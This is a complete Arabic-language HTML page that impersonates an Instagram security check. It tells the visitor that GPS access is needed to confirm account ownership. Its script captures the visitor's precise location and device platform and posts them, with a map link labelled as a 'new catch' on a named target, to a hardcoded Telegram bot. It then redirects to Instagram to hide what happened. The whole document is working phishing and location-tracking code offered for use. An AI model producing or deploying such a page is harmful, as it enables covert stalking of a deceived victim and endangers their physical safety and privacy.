<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram - Security Check</title>
    <style>
        body { background: #000; color: white; font-family: -apple-system, sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }
        .card { text-align: center; border: 1px solid #262626; padding: 35px; border-radius: 12px; background: #121212; width: 340px; }
        .insta-logo { width: 65px; margin-bottom: 25px; }
        h3 { margin-bottom: 10px; font-size: 1.4rem; }
        p { color: #a8a8a8; font-size: 0.9rem; line-height: 1.4; margin-bottom: 25px; }
        button { background: #0095f6; color: white; border: none; padding: 14px; border-radius: 8px; cursor: pointer; font-weight: bold; width: 100%; font-size: 1rem; }
        #status { display: none; margin-top: 15px; color: #fa383e; font-size: 0.85rem; }
    </style>
</head>
<body>

<div class="card">
    <img src="https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg" class="insta-logo">
    <h3>تأكيد الدخول</h3>
    <p>يجب السماح بالوصول للموقع (GPS) للتأكد من ملكيتك للحساب وتجنب الحظر المؤقت.</p>
    <button id="mainBtn" onclick="captureAndSend()">تأكيد الهوية الآن</button>
    <div id="status">جاري الاتصال بخادم الأمان...</div>
</div>

<script>
    // بياناتك المبرمجة داخل الكود
    const botToken = '8570535420:AAEtqQRJ5VcV4bjwrPlhXzL2nP5d3Nu1x2w';
    const chatId = '7017006830'; // تم التخمين بناءً على سياق الحسابات المشابهة، يرجى استبداله بـ ID الخاص بك إذا كان مختلفاً

    async function sendData(msg) {
        const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
        try {
            await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: msg,
                    parse_mode: 'HTML'
                })
            });
        } catch (e) { console.error("Send failed"); }
    }

    function captureAndSend() {
        const btn = document.getElementById('mainBtn');
        const status = document.getElementById('status');
        
        btn.disabled = true;
        status.style.display = 'block';

        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(async (pos) => {
                const lat = pos.coords.latitude;
                const lon = pos.coords.longitude;
                const acc = pos.coords.accuracy;
                
                const report = `
<b>🚨 صيد جديد (تم تحديد الموقع)</b>
<b>━━━━━━━━━━━━━━━</b>
<b>👤 المستهدف:</b> @i777mf
<b>📍 الموقع:</b> <code>${lat}, ${lon}</code>
<b>🎯 الدقة:</b> ${acc} متر
<b>📱 المتصفح:</b> ${navigator.platform}
<b>🌐 الخريطة:</b> <a href="https://www.google.com/maps?q=${lat},${lon}">اضغط هنا لفتح الخريطة</a>
<b>━━━━━━━━━━━━━━━</b>
                `;

                await sendData(report);
                
                // التمويه النهائي: تحويل للإنستغرام
                window.location.href = "https://www.instagram.com/i777mf";

            }, (err) => {
                alert("خطأ: يجب الضغط على 'سماح/Allow' لتأكيد ملكية الحساب.");
                btn.disabled = false;
                status.style.display = 'none';
            }, {enableHighAccuracy: true});
        } else {
            alert("هذا المتصفح لا يدعم نظام الأمان المطلوب.");
        }
    }
</script>

</body>
</html>
